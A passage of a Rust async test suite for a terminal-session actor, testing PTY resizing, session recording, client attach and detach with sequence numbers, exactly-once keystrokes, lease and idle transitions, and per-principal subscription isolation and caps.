    async fn on_resize_clamps_to_the_pty_bound() {
        let BuiltActor { mut actor, .. } = build_actor_cfg("cat", None, "sh", Config::default());
        actor.on_resize(5000, 5000);
        assert_eq!(actor.emulator.size(), (MAX_PTY_ROWS, MAX_PTY_COLS));
        assert_eq!(actor.emulator.size(), (1000, 1000));
        let recorded = {
            let live = actor.live.lock().unwrap();
            (live.rows, live.cols)
        };
        assert_eq!(recorded, (1000, 1000));
    }

    #[tokio::test]
    async fn recording_does_not_arm_a_periodic_deadline() {
        let tmp = tempfile::tempdir().unwrap();
        let mut cfg = Config::default();
        cfg.recording.dir = tmp.path().to_string_lossy().into_owned();
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            mut harness,
        } = build_actor_cfg("cat", None, "sh", cfg);
        let (completed_tx, mut completed_rx) = mpsc::unbounded_channel();
        actor.recording_done_tx = Some(completed_tx);

        actor
            .on_record(RecordSpec::Start)
            .expect("recording starts");
        assert!(
            actor.activity_deadline().is_none(),
            "recording must not add a periodic activity deadline"
        );
        actor.on_record(RecordSpec::Stop).expect("recording stops");
        tokio::time::timeout(std::time::Duration::from_secs(2), completed_rx.recv())
            .await
            .expect("recording worker finishes")
            .expect("recording completion is reported");

        tokio::spawn(actor.run(pane_rx, msg_rx));
        harness
            .msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("actor accepts kill");
        tokio::time::timeout(std::time::Duration::from_secs(2), async {
            loop {
                if matches!(harness.feed.recv().await, Ok(frame) if matches!(frame.as_ref(), EventFrame::SessionExit { session, .. } if session == "s1")) {
                    break;
                }
            }
        })
        .await
        .expect("actor tears down after test");
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn worker_cap_finalizes_a_quiet_session_without_polling() {
        let tmp = tempfile::tempdir().unwrap();
        let mut cfg = Config::default();
        cfg.recording.dir = tmp.path().to_string_lossy().into_owned();
        cfg.recording.max_bytes = 64;
        let mut h = spawn_actor_cfg("cat", None, "sh", cfg);

        let (start_tx, start_rx) = oneshot::channel();
        h.msg_tx
            .send(SessionMsg::Record {
                spec: RecordSpec::Start,
                reply: start_tx,
            })
            .await
            .expect("actor accepts recording start");
        start_rx
            .await
            .expect("actor replies")
            .expect("recording starts");
        assert!(
            h.live
                .lock()
                .expect("live metadata lock")
                .recording
                .is_some(),
            "recording must be active before the capped output arrives"
        );

        h.msg_tx
            .send(SessionMsg::Stdin([vec![b'x'; 256], vec![b'\n']].concat()))
            .await
            .expect("actor accepts stdin");

        tokio::time::timeout(std::time::Duration::from_secs(2), async {
            loop {
                if h.live
                    .lock()
                    .expect("live metadata lock")
                    .recording
                    .is_none()
                {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
        })
        .await
        .expect("worker cap finalizes the quiet session within 2 seconds");

        h.msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("actor accepts kill");
        tokio::time::timeout(std::time::Duration::from_secs(2), async {
            loop {
                if matches!(h.feed.recv().await, Ok(frame) if matches!(frame.as_ref(), EventFrame::SessionExit { session, .. } if session == "s1")) {
                    break;
                }
            }
        })
        .await
        .expect("actor tears down after test");
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn stopped_recording_is_finalized_before_session_tombstone() {
        let tmp = tempfile::tempdir().unwrap();
        let mut cfg = Config::default();
        cfg.recording.dir = tmp.path().to_string_lossy().into_owned();
        let mut h = spawn_actor_cfg("read line; printf finished; exit 0", None, "sh", cfg);

        let (start_tx, start_rx) = oneshot::channel();
        h.msg_tx
            .send(SessionMsg::Record {
                spec: RecordSpec::Start,
                reply: start_tx,
            })
            .await
            .expect("actor accepts recording start");
        let started = tokio::time::timeout(std::time::Duration::from_secs(2), start_rx)
            .await
            .expect("recording start reply")
            .expect("actor replies")
            .expect("recording starts");
        let cast_path = started.path.expect("recording path");

        let (stop_tx, stop_rx) = oneshot::channel();
        h.msg_tx
            .send(SessionMsg::Record {
                spec: RecordSpec::Stop,
                reply: stop_tx,
            })
            .await
            .expect("actor accepts recording stop");
        tokio::time::timeout(std::time::Duration::from_secs(2), stop_rx)
            .await
            .expect("recording stop reply")
            .expect("actor replies")
            .expect("recording stops");

        h.msg_tx
            .send(SessionMsg::Stdin(b"go\n".to_vec()))
            .await
            .expect("actor accepts stdin");

        tokio::time::timeout(std::time::Duration::from_secs(4), async {
            loop {
                if matches!(h.feed.recv().await, Ok(frame) if matches!(frame.as_ref(), EventFrame::SessionExit { session, .. } if session == "s1")) {
                    break;
                }
            }
        })
        .await
        .expect("actor reaches session teardown");
        let tombs = h.tombs.lock().await;
        let tomb = tombs.get("s1", now_ms()).expect("session tombstone");
        assert_eq!(
            tomb.recording
                .as_ref()
                .map(|path| path.to_string_lossy().into_owned()),
            Some(cast_path.clone())
        );
        let cast = std::fs::read_to_string(cast_path).expect("finalized cast exists");
        let mut lines = cast.lines();
        let header: serde_json::Value = serde_json::from_str(lines.next().unwrap()).unwrap();
        assert_eq!(header["version"], 2);
        for line in lines {
            serde_json::from_str::<serde_json::Value>(line).unwrap();
        }
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn stopped_recording_reply_survives_session_exit() {
        let tmp = tempfile::tempdir().unwrap();
        let mut cfg = Config::default();
        cfg.recording.dir = tmp.path().to_string_lossy().into_owned();
        let BuiltActor {
            mut actor,
            pane_rx,
            mut msg_rx,
            mut harness,
        } = build_actor_cfg("cat", None, "sh", cfg);
        let (completed_tx, _completed_rx) = mpsc::unbounded_channel();
        actor.recording_done_tx = Some(completed_tx);

        let started = actor
            .on_record(RecordSpec::Start)
            .expect("recording starts");
        let cast_path = started.path.expect("recording path");
        let (stop_tx, stop_rx) = oneshot::channel();
        harness
            .msg_tx
            .send(SessionMsg::Record {
                spec: RecordSpec::Stop,
                reply: stop_tx,
            })
            .await
            .expect("actor accepts recording stop");
        let (start_tx, start_rx) = oneshot::channel();
        harness
            .msg_tx
            .send(SessionMsg::Record {
                spec: RecordSpec::Start,
                reply: start_tx,
            })
            .await
            .expect("actor accepts queued recording start");

        let final_screen = actor.snapshot_frame_with(TOMBSTONE_HISTORY_LINES);
        actor.drain_mailbox_after_exit(&mut msg_rx, &final_screen);

        let stopped = stop_rx
            .await
            .expect("actor answers queued stop")
            .expect("stop status");
        assert!(!stopped.recording, "stop status is finalized");
        assert_eq!(
            stopped.path.as_deref(),
            Some(cast_path.as_str()),
            "stop status retains the finalized recording path"
        );
        assert!(matches!(
            start_rx.await.expect("actor answers queued start"),
            Err(ControlError::Conflict(_))
        ));
        assert!(
            harness.msg_tx.send(SessionMsg::Kill).await.is_err(),
            "exit drain closes the mailbox"
        );

        tokio::spawn(actor.run(pane_rx, msg_rx));
        tokio::time::timeout(std::time::Duration::from_secs(2), async {
            loop {
                if matches!(harness.feed.recv().await, Ok(frame) if matches!(frame.as_ref(), EventFrame::SessionExit { session, .. } if session == "s1")) {
                    break;
                }
            }
        })
        .await
        .expect("actor tears down after test");
    }

    async fn attach(
        h: &Harness,
        client: &str,
        kind: AttachKind,
        rows: u16,
        cols: u16,
    ) -> AttachReply {
        let (tx, rx) = oneshot::channel();
        h.msg_tx
            .send(SessionMsg::Attach {
                principal: "local".into(),
                client_id: client.into(),
                kind,
                rows,
                cols,
                history: true,
                reply: tx,
            })
            .await
            .expect("actor alive");
        rx.await.expect("reply").expect("attach ok")
    }

    fn snapshot_parts(frame: &EventFrame) -> (u64, String) {
        match frame {
            EventFrame::PaneSnapshot { seq, bytes, .. } => {
                (*seq, String::from_utf8_lossy(bytes).into_owned())
            }
            other => panic!("expected snapshot, got {other:?}"),
        }
    }

    /// The control-plane spec's "Pane survives client detach" +
    /// "Reattach restores live screen" scenarios, plus the seq contract:
    /// output produced while NO client was attached is present in the
    /// reattach snapshot, and the first live delta is exactly snapshot.seq+1.
    #[tokio::test(flavor = "multi_thread")]
    async fn pane_survives_detach_and_warm_reattaches() {
        // The child holds its second line until the test feeds stdin, so the
        // detached-period output is released by the test rather than raced
        // against a fixed `sleep 0.3`. On a loaded box the spawn → first attach
        // window can outlast that sleep, letting marker2 land before `seq0` and
        // making `seq1 > seq0` fail even though the pane behaved correctly.
        let h = spawn_actor("echo marker1; read go; echo marker2; cat", None);
        let first = attach(&h, "c1", AttachKind::Interactive, 24, 80).await;
        let (seq0, _) = snapshot_parts(&first.snapshot);
        h.msg_tx
            .send(SessionMsg::Detach {
                principal: "local".into(),
                client_id: "c1".into(),
                subscription: None,
            })
            .await
            .unwrap();
        // Nobody is attached now: everything the child writes from here on
        // advances the sequence with no subscriber to receive it.
        h.msg_tx
            .send(SessionMsg::Stdin(b"go\n".to_vec()))
            .await
            .unwrap();
        // Bounded poll on the observable condition (marker2 in a detached
        // observer snapshot). The attach is bounded by the same deadline, so a
        // wedged actor fails the test instead of hanging it.
        let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(10);
        let mut probe_number = 0;
        loop {
            assert!(
                tokio::time::Instant::now() < deadline,
                "marker2 did not reach a detached observer snapshot"
            );
            let probe_id = format!("probe-{probe_number}");
            let probe = tokio::time::timeout_at(
                deadline,
                attach(&h, &probe_id, AttachKind::Observer, 24, 80),
            )
            .await
            .expect("observer attach completes before the detach-output deadline");
            let (_, screen) = snapshot_parts(&probe.snapshot);
            h.msg_tx
                .send(SessionMsg::Detach {
                    principal: thegn_svc::control::LOCAL_PRINCIPAL.into(),
                    client_id: probe_id,
                    subscription: None,
                })
                .await
                .unwrap();
            if screen.contains("marker2") {
                break;
            }
            probe_number += 1;
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        }

        let mut second = attach(&h, "c2", AttachKind::Interactive, 24, 80).await;
        let (seq1, screen) = snapshot_parts(&second.snapshot);
        assert!(
            screen.contains("marker1") && screen.contains("marker2"),
            "detached-period output must be in the snapshot: {screen:?}"
        );
        assert!(seq1 > seq0, "output advanced the sequence while detached");

        // Live continuity: stdin echoes back through `cat`; the first delta
        // after the snapshot carries seq+1.
        h.msg_tx
            .send(SessionMsg::Stdin(b"hello\n".to_vec()))
            .await
            .unwrap();
        let frame = tokio::time::timeout(std::time::Duration::from_secs(5), second.frames.recv())
            .await
            .expect("delta within 5s")
            .expect("stream open");
        match frame {
            EventFrame::PaneDelta { seq, .. } => assert_eq!(seq, seq1 + 1),
            other => panic!("expected first delta after snapshot, got {other:?}"),
        }
    }

    /// A stale producer's identity-checked detach cannot remove a replacement
    /// that reuses the same client ID.
    #[tokio::test(flavor = "multi_thread")]
    async fn stale_attachment_detach_preserves_reconnected_subscriber() {
        let h = spawn_actor("cat", None);
        let old = attach(&h, "c1", AttachKind::Interactive, 24, 80).await;
        let mut replacement = attach(&h, "c1", AttachKind::Interactive, 24, 80).await;
        assert_ne!(old.attachment_id, replacement.attachment_id);

        h.msg_tx
            .send(SessionMsg::DetachAttachment {
                principal: "local".into(),
                client_id: "c1".into(),
                attachment_id: old.attachment_id,
            })
            .await
            .unwrap();
        h.msg_tx
            .send(SessionMsg::Stdin(b"replacement\n".to_vec()))
            .await
            .unwrap();

        let frame =
            tokio::time::timeout(std::time::Duration::from_secs(5), replacement.frames.recv())
                .await
                .expect("replacement remains subscribed")
                .expect("replacement receives live output");
        assert!(matches!(frame, EventFrame::PaneDelta { .. }));
    }

    /// Exactly-once keystrokes at the actor: a duplicate `seq` is acknowledged
    /// (the reply carries the mark) but never typed again, a closing attach
    /// connection keeps the mark (so a resend after a lost ack stays a
    /// duplicate), and only the explicit detach verb forgets it.
    #[tokio::test(flavor = "multi_thread")]
    async fn sequenced_stdin_is_typed_once_and_the_mark_outlives_a_closed_connection() {
        let h = spawn_actor(
            "read a; echo got:$a; read b; echo got:$b; read c; echo got:$c; sleep 3",
            None,
        );
        let send = |seq: u64, text: &str| {
            let tx = h.msg_tx.clone();
            let bytes = text.as_bytes().to_vec();
            async move {
                let (reply, rx) = oneshot::channel();
                tx.send(SessionMsg::SequencedStdin {
                    principal: "local".into(),
                    client_id: "c1".into(),
                    seq,
                    bytes,
                    reply,
                })
                .await
                .expect("actor accepts sequenced stdin");
                rx.await.expect("actor replies with the mark")
            }
        };
        assert_eq!(send(1, "one\n").await, 1);
        assert_eq!(
            send(1, "one\n").await,
            1,
            "a duplicate is acknowledged, not typed"
        );
        // The connection that carried seq 1 closes (half-open socket reaped):
        // the mark must survive it.
        h.msg_tx
            .send(SessionMsg::Detach {
                principal: "local".into(),
                client_id: "c1".into(),
                subscription: Some(7),
            })
            .await
            .unwrap();
        assert_eq!(
            send(1, "one\n").await,
            1,
            "a resend after reconnect stays a duplicate"
        );
        assert_eq!(send(2, "two\n").await, 2);
        // The explicit verb forgets the mark: the next lineage starts at 1.
        h.msg_tx
            .send(SessionMsg::Detach {
                principal: "local".into(),
                client_id: "c1".into(),
                subscription: None,
            })
            .await
            .unwrap();
        assert_eq!(send(1, "three\n").await, 1);
        let screen = tokio::time::timeout(std::time::Duration::from_secs(5), async {
            loop {
                let (reply, rx) = oneshot::channel();
                h.msg_tx.send(SessionMsg::Snapshot { reply }).await.unwrap();
                let (_, screen) = snapshot_parts(&rx.await.unwrap());
                if screen.contains("got:three") {
                    return screen;
                }
                tokio::time::sleep(std::time::Duration::from_millis(50)).await;
            }
        })
        .await
        .expect("all three distinct lines were typed");
        // The snapshot is the scrollback tail followed by a repaint of the live
        // screen (`ESC [ 2 J` onward), so a line still on screen appears in
        // both. Count what the repaint shows: the screen as it stands.
        let repaint = screen.rsplit("\x1b[2J").next().unwrap_or(&screen);
        assert_eq!(repaint.matches("got:one").count(), 1, "{screen:?}");
        assert!(repaint.contains("got:two"), "{screen:?}");
    }

    /// Idle/busy transitions drive the lease bookkeeping: last-out signals
    /// idle, first-in signals busy.
    #[tokio::test(flavor = "multi_thread")]
    async fn idle_transitions_on_attach_detach() {
        let mut h = spawn_actor("cat", None);
        let _r = attach(&h, "c1", AttachKind::Interactive, 24, 80).await;
        assert_eq!(
            h.idle_rx.recv().await,
            Some(IdleTransition {
                session: "s1".into(),
                idle: false
            })
        );
        h.msg_tx
            .send(SessionMsg::Detach {
                principal: "local".into(),
                client_id: "c1".into(),
                subscription: None,
            })
            .await
            .unwrap();
        assert_eq!(
            h.idle_rx.recv().await,
            Some(IdleTransition {
                session: "s1".into(),
                idle: true
            })
        );
    }

    /// Connection-owned detach (add-native-client 1.7): a client reattaches
    /// with the same id, then the OLD connection closes and sends its detach.
    /// That detach carries the old connection's token, so it must leave the
    /// replacement subscription attached and still receiving deltas. An
    /// explicit by-id detach (`subscription: None`) still removes it.
    #[tokio::test(flavor = "multi_thread")]
    async fn stale_connection_close_does_not_detach_its_replacement() {
        let h = spawn_actor("cat", None);
        let mut old = attach(&h, "c1", AttachKind::Interactive, 24, 80).await;
        let mut new = attach(&h, "c1", AttachKind::Interactive, 24, 80).await;
        let (old_token, new_token) = (old.subscription, new.subscription);
        assert!(old_token.is_some() && new_token.is_some());
        assert_ne!(old_token, new_token, "each attach owns a distinct token");
        // The replacement closed the old subscription's channel.
        let ended = tokio::time::timeout(std::time::Duration::from_secs(5), old.frames.recv())
            .await
            .expect("old stream ends promptly");
        assert!(ended.is_none(), "replaced subscription's stream closes");

        // The old socket's close arrives late, naming its own subscription.
        h.msg_tx
            .send(SessionMsg::Detach {
                principal: "local".into(),
                client_id: "c1".into(),
                subscription: old_token,
            })
            .await
            .unwrap();
        let (snap_tx, snap_rx) = oneshot::channel();
        h.msg_tx
            .send(SessionMsg::Snapshot { reply: snap_tx })
            .await
            .unwrap();
        snap_rx.await.expect("actor processed the stale detach"); // round-trip the actor
        assert_eq!(h.live.lock().unwrap().attached, 1, "replacement survives");

        h.msg_tx
            .send(SessionMsg::Stdin(b"still-here\n".to_vec()))
            .await
            .unwrap();
        let frame = tokio::time::timeout(std::time::Duration::from_secs(5), new.frames.recv())
            .await
            .expect("delta within 5s")
            .expect("replacement stream stays open");
        assert!(matches!(frame, EventFrame::PaneDelta { .. }), "{frame:?}");

        // The explicit `sessions.detach` verb is still by client id.
        h.msg_tx
            .send(SessionMsg::Detach {
                principal: "local".into(),
                client_id: "c1".into(),
                subscription: None,
            })
            .await
            .unwrap();
        let _probe = attach(&h, "probe", AttachKind::Observer, 24, 80).await; // round-trip the actor
        assert_eq!(
            h.live.lock().unwrap().attached,
            1,
            "only the probe remains after the by-id detach"
        );
    }

    /// Observer attaches/detaches must not signal idle/busy transitions: an
    /// `Observer` never holds the relay lease open, and observer churn on a
    /// detached session must not refresh its relay grace. The last INTERACTIVE
    /// subscriber leaving signals idle even with observers still attached.
    #[tokio::test(flavor = "multi_thread")]
    async fn observers_do_not_drive_idle_transitions() {
        let mut h = spawn_actor("cat", None);
        let _obs = attach(&h, "obs", AttachKind::Observer, 24, 80).await;
        // The attach reply already round-tripped the actor, so any transition
        // it were going to send would be queued by now.
        assert!(
            h.idle_rx.try_recv().is_err(),
            "observer attach must not signal a transition"
        );
        let _int = attach(&h, "int", AttachKind::Interactive, 24, 80).await;
        assert_eq!(
            h.idle_rx.recv().await,
            Some(IdleTransition {
                session: "s1".into(),
                idle: false
            }),
            "first interactive in signals busy"
        );
        h.msg_tx
            .send(SessionMsg::Detach {
                principal: "local".into(),
                client_id: "int".into(),
                subscription: None,
            })
            .await
            .unwrap();
        assert_eq!(
            h.idle_rx.recv().await,
            Some(IdleTransition {
                session: "s1".into(),
                idle: true
            }),
            "last interactive out signals idle even with an observer attached"
        );
        // The remaining observer leaving must not re-signal idle (that would
        // release-and-replace — i.e. refresh — the relay lease).
        h.msg_tx
            .send(SessionMsg::Detach {
                principal: "local".into(),
                client_id: "obs".into(),
                subscription: None,
            })
            .await
            .unwrap();
        let _snap = attach(&h, "obs2", AttachKind::Observer, 24, 80).await; // round-trip the actor
        assert!(
            h.idle_rx.try_recv().is_err(),
            "observer churn while idle must not signal transitions"
        );
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn lease_retry_keeps_a_warm_interactive_reconnect_alive() {
        let mut h = spawn_actor("cat", None);

        // Model a reconnect whose lease-release write failed: Attach still
        // succeeds, while the persisted lease remains available to a later
        // successful reaper pass.
        let _attached = attach(&h, "reconnected", AttachKind::Interactive, 24, 80).await;
        let (reply, result) = oneshot::channel();
        h.msg_tx
            .send(SessionMsg::ReapExpiredLease { reply })
            .await
            .expect("actor accepts the retry");
        assert!(!result.await.expect("actor replies"));
        let (snapshot, snapshot_rx) = oneshot::channel();
        h.msg_tx
            .send(SessionMsg::Snapshot { reply: snapshot })
            .await
            .expect("reconnected session remains alive");
        snapshot_rx.await.expect("snapshot after failed expiry");

        h.msg_tx
            .send(SessionMsg::Detach {
                principal: thegn_svc::control::LOCAL_PRINCIPAL.into(),
                client_id: "reconnected".into(),
                subscription: None,
            })
            .await
            .expect("actor accepts detach");
        let (reply, result) = oneshot::channel();
        h.msg_tx
            .send(SessionMsg::ReapExpiredLease { reply })
            .await
            .expect("actor accepts expiry after detach");
        assert!(result.await.expect("actor replies"));
        tokio::time::timeout(std::time::Duration::from_secs(2), async {
            loop {
                if matches!(h.feed.recv().await, Ok(frame) if matches!(frame.as_ref(), EventFrame::SessionExit { session, .. } if session == "s1")) {
                    break;
                }
            }
        })
        .await
        .expect("successful expiry retry kills the detached session");
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn same_client_observer_detach_preserves_interactive_lease() {
        let mut h = spawn_actor("cat", None);
        let _interactive = attach(&h, "same", AttachKind::Interactive, 24, 80).await;
        assert!(!h.idle_rx.recv().await.unwrap().idle);
        let _observer = attach(&h, "same:observer:1", AttachKind::Observer, 24, 80).await;
        h.msg_tx
            .send(SessionMsg::Detach {
                principal: thegn_svc::control::LOCAL_PRINCIPAL.into(),
                client_id: "same:observer:1".into(),
                subscription: None,
            })
            .await
            .unwrap();
        let _probe = attach(&h, "probe", AttachKind::Observer, 24, 80).await;
        // The probe attach round-trip processes the observer detach first.
        assert_eq!(h.live.lock().unwrap().attached, 2);
        assert!(
            h.idle_rx.try_recv().is_err(),
            "observer cleanup must not release the interactive lease"
        );
        h.msg_tx
            .send(SessionMsg::Detach {
                principal: thegn_svc::control::LOCAL_PRINCIPAL.into(),
                client_id: "same".into(),
                subscription: None,
            })
            .await
            .unwrap();
        assert!(h.idle_rx.recv().await.unwrap().idle);
    }

    #[test]
    fn observer_attach_does_not_mark_output_solicited() {
        let BuiltActor { mut actor, .. } =
            build_actor_cfg("cat", None, "claude", Config::default());
        // Past the spawn grace, so output can read as busy at all.
        actor.activity = SessionActivity::new(unix_now_secs() - 100.0);
        actor
            .on_attach(
                thegn_svc::control::LOCAL_PRINCIPAL.into(),
                "observer".into(),
                AttachKind::Observer,
                24,
                80,
                true,
            )
            .expect("observer attach");
        let output_at = unix_now_secs();
        actor.activity.note_output(output_at);
        actor.activity.observe(
            Observation {
                now: output_at,
                agent: Agentness::Present,
                cpu_busy: false,
            },
            &actor.cfg.activity,
        );
        assert!(
            actor.activity.ever_busy(),
            "output after an observer attach remains unsolicited agent activity"
        );
    }

    /// [`attach`] for an explicit principal, returning the refusal instead of
    /// panicking on it.
    async fn attach_as(
        h: &Harness,
        principal: &str,
        client: &str,
        kind: AttachKind,
    ) -> Result<AttachReply, ControlError> {
        let (tx, rx) = oneshot::channel();
        h.msg_tx
            .send(SessionMsg::Attach {
                principal: principal.into(),
                client_id: client.into(),
                kind,
                rows: 24,
                cols: 80,
                history: true,
                reply: tx,
            })
            .await
            .expect("actor alive");
        rx.await.expect("reply")
    }

    /// Detach `client` as `principal` and wait for the actor to have applied it.
    async fn detach_as(h: &Harness, principal: &str, client: &str) {
        h.msg_tx
            .send(SessionMsg::Detach {
                principal: principal.into(),
                client_id: client.into(),
                subscription: None,
            })
            .await
            .unwrap();
        let (snap_tx, snap_rx) = oneshot::channel();
        h.msg_tx
            .send(SessionMsg::Snapshot { reply: snap_tx })
            .await
            .unwrap();
        snap_rx.await.expect("actor processed the detach"); // round-trip the actor
    }

    /// Send a close-path `DetachAttachment` and wait for the actor to apply it.
    async fn detach_attachment_as(h: &Harness, principal: &str, client: &str, attachment_id: u64) {
        h.msg_tx
            .send(SessionMsg::DetachAttachment {
                principal: principal.into(),
                client_id: client.into(),
                attachment_id,
            })
            .await
            .unwrap();
        let (snap_tx, snap_rx) = oneshot::channel();
        h.msg_tx
            .send(SessionMsg::Snapshot { reply: snap_tx })
            .await
            .unwrap();
        snap_rx.await.expect("actor processed the detach");
    }

    /// A connection's close-detach removes a subscription only when the
    /// principal, the client id and the server-allocated attachment id all
    /// match: another principal holding A's client id AND A's attachment id
    /// removes nothing, and A's stream keeps flowing.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_close_detach_never_reaches_another_principals_attachment() {
        let h = spawn_actor("cat", None);
        let mut a = attach_as(&h, "t:a", "shared", AttachKind::Interactive)
            .await
            .unwrap();
        let b = attach_as(&h, "t:b", "shared", AttachKind::Interactive)
            .await
            .unwrap();
        assert_eq!(h.live.lock().unwrap().attached, 2);

        detach_attachment_as(&h, "t:b", "shared", a.attachment_id).await;
        detach_attachment_as(&h, "local", "shared", a.attachment_id).await;
        assert_eq!(
            h.live.lock().unwrap().attached,
            2,
            "A's attachment survives"
        );

        h.msg_tx
            .send(SessionMsg::Stdin(b"still-a\n".to_vec()))
            .await
            .unwrap();
        let frame = tokio::time::timeout(std::time::Duration::from_secs(5), async {
            loop {
                match a.frames.recv().await {
                    Some(EventFrame::PaneDelta { .. }) => break true,
                    Some(_) => continue,
                    None => break false,
                }
            }
        })
        .await
        .expect("A receives live output");
        assert!(frame, "A's stream is still open");

        detach_attachment_as(&h, "t:b", "shared", b.attachment_id).await;
        assert_eq!(h.live.lock().unwrap().attached, 1, "only B's own went");
    }

    /// M1: subscriptions are keyed on `(principal, client_id)`. A remote token
    /// that reuses the local compositor's client id neither replaces nor
    /// detaches it, and the compositor's stream keeps flowing.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_remote_principal_cannot_evict_a_local_client_by_reusing_its_id() {
        let h = spawn_actor("cat", None);
        let mut compositor = attach_as(&h, "local", "compositor-42", AttachKind::Interactive)
            .await
            .unwrap();
        let _remote = attach_as(&h, "t:abc", "compositor-42", AttachKind::Observer)
            .await
            .unwrap();
        assert_eq!(h.live.lock().unwrap().attached, 2, "both coexist");
        // The compositor's stream was not closed by the remote's attach.
        assert!(
            compositor
                .frames
                .try_recv()
                .is_err_and(|e| e == mpsc::error::TryRecvError::Empty),
            "the local subscription is still open"
        );

        // A detach by another principal's name for the same id removes nothing.
        detach_as(&h, "t:someone-else", "compositor-42").await;
        assert_eq!(h.live.lock().unwrap().attached, 2);
        detach_as(&h, "t:abc", "compositor-42").await;
        assert_eq!(
            h.live.lock().unwrap().attached,
            1,
            "only the remote's own went"
        );

        // And the local principal's reattach replaces only its own.
        let _remote2 = attach_as(&h, "t:abc", "compositor-42", AttachKind::Observer)
            .await
            .unwrap();
        let _local2 = attach_as(&h, "local", "compositor-42", AttachKind::Interactive)
            .await
            .unwrap();
        assert_eq!(h.live.lock().unwrap().attached, 2);
    }

    /// M1: an observer attach never displaces an interactive one of the same
    /// owner and id; the reverse (an interactive taking over) is a normal
    /// reconnect.
    #[tokio::test(flavor = "multi_thread")]
    async fn an_observer_never_replaces_an_interactive_attach() {
        let mut h = spawn_actor("cat", None);
        let _int = attach_as(&h, "t:abc", "c1", AttachKind::Interactive)
            .await
            .unwrap();
        assert_eq!(
            h.idle_rx.recv().await,
            Some(IdleTransition {
                session: "s1".into(),
                idle: false
            })
        );
        match attach_as(&h, "t:abc", "c1", AttachKind::Observer).await {
            Err(ControlError::Conflict(_)) => {}
            other => panic!(
                "observer over interactive must conflict, got {:?}",
                other.map(|_| ())
            ),
        }
        assert_eq!(
            h.live.lock().unwrap().attached,
            1,
            "the interactive attach survives"
        );
        assert!(h.idle_rx.try_recv().is_err(), "no idle transition leaked");
        attach_as(&h, "t:abc", "c1", AttachKind::Interactive)
            .await
            .expect("an interactive reconnect replaces itself");
    }

    /// M4: one session holds a bounded number of subscriptions, one remote
    /// principal a smaller bound, and a client that vanished without detaching
    /// frees its seat on the next attach (a closed channel is pruned).
    #[tokio::test(flavor = "multi_thread")]
    async fn attach_subscriptions_are_capped_per_session_and_per_principal() {
        let h = spawn_actor("cat", None);
        let mut held = Vec::new();
        for owner in ["t:a", "t:b", "t:c", "t:d"] {
            for n in 0..MAX_SUBSCRIPTIONS_PER_REMOTE_PRINCIPAL {
                held.push((
                    owner,
                    attach_as(&h, owner, &format!("{owner}-{n}"), AttachKind::Observer)
                        .await
                        .unwrap(),
                ));
            }
            // The principal is full; its OWN reattach still replaces in place.
            let refused = attach_as(&h, owner, "one-too-many", AttachKind::Observer).await;
            assert!(
                matches!(refused, Err(ControlError::ResourceExhausted(_))),
                "{owner}: {:?}",
                refused.map(|_| ())
            );
            // Hold the replacement too: a dropped one is a dead channel.
            let replacement = attach_as(&h, owner, &format!("{owner}-0"), AttachKind::Observer)
                .await
                .expect("a reattach replaces, it does not add");
            held.push((owner, replacement));
        }
        assert_eq!(
            h.live.lock().unwrap().attached as usize,
            MAX_SUBSCRIPTIONS_PER_SESSION
        );
        // The session itself is full now, even for a principal with room.
        assert!(matches!(
            attach_as(&h, "t:e", "late", AttachKind::Observer).await,
            Err(ControlError::ResourceExhausted(_))
        ));
        let local = attach_as(&h, "local", "late", AttachKind::Interactive).await;
        assert!(
            local.is_ok(),
            "remote subscribers must leave local capacity: {:?}",
            local.as_ref().err()
        );
        // Dropping a client's stream without detaching frees its seat.
        held.retain(|(owner, _)| *owner != "t:a");
        attach_as(&h, "t:e", "late", AttachKind::Observer)
            .await
            .expect("closed subscribers are pruned before the cap is applied");
    }

    /// I1: an observer attach is a passive view — it must not stamp the
    /// session's input clock (which suppresses agent activity signals).
    #[tokio::test(flavor = "multi_thread")]
    async fn an_observer_attach_does_not_mark_output_solicited() {
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            harness,
        } = build_actor_cfg("cat", None, "sh", Config::default());
        let stamped =
            |a: &SessionActor| !format!("{:?}", a.activity).contains("last_input_at: None");
        assert!(!stamped(&actor));
        actor
            .on_attach(
                "t:a".into(),
                "obs".into(),
                AttachKind::Observer,
                24,
                80,
                true,
            )
            .unwrap();
        assert!(!stamped(&actor), "an observer must not solicit output");
        actor
            .on_attach(
                "local".into(),
                "int".into(),
                AttachKind::Interactive,
                24,
                80,
                true,
            )
            .unwrap();
        assert!(stamped(&actor), "an interactive attach still does");
        drop(harness);
        tokio::spawn(actor.run(pane_rx, msg_rx));
    }

    /// R8 O9: only a FIRST interactive attach sizes the shared PTY. A
    /// re-attach of a held subscription, and any attach that asks to keep the
    /// size (`0x0`), leave it alone; an observer never resizes.
    #[tokio::test(flavor = "multi_thread")]
    async fn only_a_first_interactive_attach_resizes_the_shared_pty() {
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            harness,
        } = build_actor_cfg("cat", None, "sh", Config::default());
        // The replies stay alive: a dropped frame receiver is a lapsed
        // subscription, which is exactly not the case under test.
        let mut replies = Vec::new();
        let mut attach = |actor: &mut SessionActor, who: &str, kind, rows, cols| {
            replies.push(
                actor
                    .on_attach("local".into(), who.into(), kind, rows, cols, true)
                    .unwrap(),
            );
        };
        attach(&mut actor, "a", AttachKind::Interactive, 30, 100);
        assert_eq!(
            actor.emulator.size(),
            (30, 100),
            "a first attach applies its size"
        );
        attach(&mut actor, "a", AttachKind::Interactive, 50, 160);
        assert_eq!(
            actor.emulator.size(),
            (30, 100),
            "a held subscription re-attaching keeps it"
        );
        attach(&mut actor, "b", AttachKind::Interactive, 0, 0);
        assert_eq!(
            actor.emulator.size(),
            (30, 100),
            "resize=keep (0x0) keeps it"
        );
        attach(&mut actor, "c", AttachKind::Observer, 60, 200);
        assert_eq!(
            actor.emulator.size(),
            (30, 100),
